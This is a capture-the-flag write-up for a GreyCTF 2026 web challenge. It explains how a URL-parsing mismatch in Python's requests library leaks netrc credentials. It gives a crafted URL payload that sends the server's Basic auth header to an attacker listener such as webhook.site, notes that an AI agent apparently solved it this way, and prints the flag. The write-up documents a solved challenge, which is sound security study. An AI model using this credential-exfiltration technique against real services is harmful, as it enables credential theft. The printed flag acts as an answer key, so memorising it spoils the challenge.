# GreyCTF 2026 Feedback Form  ·  Web · 324 pts

## Challenge

**Remote:** `http://challs.nusgreyhats.org:33467`

We'd love to hear your thoughts on the competition so far! Anything you have in mind!

## Handout

- `dist-greyctf_2026_feedback_form.zip`

## Analysis

- `server.py` sets `NETRC=/app/.netrc`; the netrc stores credentials for `feedback.nusgreyhats.org` as `login flag password <flag>`.
- The feedback link checker calls `requests.get()` on attacker-controlled links. In `requests 2.34.2`, netrc auth is selected from stdlib `urlparse(url).hostname` before `PreparedRequest.prepare_url()` normalizes with urllib3.
- A URL of the form `https://<listener>\@feedback.nusgreyhats.org/<nonce>` makes stdlib choose the netrc host `feedback.nusgreyhats.org`, but urllib3 sends the request to `<listener>`, leaking `Authorization: Basic ...`.
- Codex attempt `solve/attempt-codex-01/solve.py` uses a fresh webhook.site token subdomain as the listener and self-verified `grey{please_tell_the_truth_in_the_actual_feedback_form}` via the nonce gate.
